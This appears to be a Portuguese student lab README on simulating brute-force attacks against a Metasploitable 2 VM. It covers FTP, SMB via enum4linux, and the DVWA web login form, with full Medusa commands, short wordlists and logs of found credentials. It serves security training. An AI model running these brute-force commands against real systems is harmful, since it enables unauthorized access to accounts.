# Sobre o projeto
Uso de Kali linux e Medusa para simular ataques de força bruta a um sistema vulnerável (Metasploitable 2).

## Recursos utilizados
- Kali Linux
	- nmap
	- medusa
		- ftp
		- web-form/http
		- smbnt
	- wordlists
# FTP
Simulação de um ataque de força bruta a um servidor FTP exposto
`Nmap -sV` usado para identificar serviços e suas versões

```bash
medusa -h 'ip' -U users.txt -P pass.txt -M ftp -t 6 # -t : threads
```

# SMB
Simulação de um ataque de força bruta a um servidor SMB exposto

Enum4linux usado para identificar usuários cadastrados no sistema alvo
```zsh
enum4linux -a 192.168.56.102 | tee enum4_output.txt                

```

```zsh
# wordlists
echo -e "user\nmsfadmin\nservice" > smb_users.txt  # baseada no enum4linux
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

medusa -h 192.168.56.102 -M smbnt -U smb_users.txt -P senhas_spray.txt -t 2 -T 50


2026-12-17 21:33:39 ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]

```

# Formulário online

Simulação de ataque de força bruta a um formulário de login usando medusa.

Durante a aula, foi orientado o uso do módulo http `-M http`, porém os resultados apontavam que este módulo não estava suportando os modificadores informados. Utilizando IA, verifiquei que o módulo correto seria o `web-form`. Após utilizar código de [pull request](https://github.com/jmk-foofus/medusa/pull/63/), debugar e realizar novo teste, consegui obter o resultado sem erros. O processo envolveu comandos como ` ./configure --enable-module-ssh=no --enable-module-web-form=yes` para configurar o repositório e `make -j$(nproc)` para gerar a versão com o PR do Medusa.

```zsh
medusa -h 192.168.56.102 -U users.txt -P pass.txt \             
-M web-form \
-m FORM-DATA:'post?username=&password=&Login=Login' \
-m FORM:'/dvwa/login.php' \
-m DENY-SIGNAL:'Login failed' \
-t 10
Medusa v2.3_rc1 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

2026-12-17 22:07:38 ACCOUNT CHECK: [web-form] Host: 192.168.56.102 (1 of 1, 0 complete) User: password (3 of 5, 2 complete) Password: 123456 (1 of 4 complete)
2026-12-17 22:07:38 ACCOUNT CHECK: [web-form] Host: 192.168.56.102 (1 of 1, 0 complete) User: 123456 (1 of 5, 2 complete) Password: msfadmin (1 of 4 complete)
2026-12-17 22:07:38 ACCOUNT CHECK: [web-form] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (2 of 5, 2 complete) Password: password (1 of 4 complete)
2026-12-17 22:07:38 ACCOUNT FOUND: [web-form] Host: 192.168.56.102 User: admin Password: password [SUCCESS]
2026-12-17 22:07:38 ACCOUNT CHECK: [web-form] Host: 192.168.56.102 (1 of 1, 0 complete) User: 123456 (1 of 5, 4 complete) Password: 123456 (2 of 4 complete)
2026-12-17 22:07:38 ACCOUNT CHECK: [web-form] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (2 of 5, 4 complete) Password: msfadmin (2 of 4 complete)
2026-12-17 22:07:38 ACCOUNT CHECK: [web-form] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (2 of 5, 5 complete) Password: 123456 (3 of 4 complete)
2026-12-17 22:07:38 ACCOUNT CHECK: [web-form] Host: 192.168.56.102 (1 of 1, 0 complete) User: 123456 (1 of 5, 6 complete) Password: password (3 of 4 complete)
2026-12-17 22:07:38 ACCOUNT CHECK: [web-form] Host: 192.168.56.102 (1 of 1, 0 complete) User: admin (2 of 5, 6 complete) Password: qwerty (4 of 4 complete)
2026-12-17 22:07:38 ACCOUNT CHECK: [web-form] Host: 192.168.56.102 (1 of 1, 0 complete) User: password (3 of 5, 6 complete) Password: password (2 of 4 complete)
2026-12-17 22:07:38 ACCOUNT CHECK: [web-form] Host: 192.168.56.102 (1 of 1, 0 complete) User: 123456 (1 of 5, 6 complete) Password: qwerty (4 of 4 complete)
```

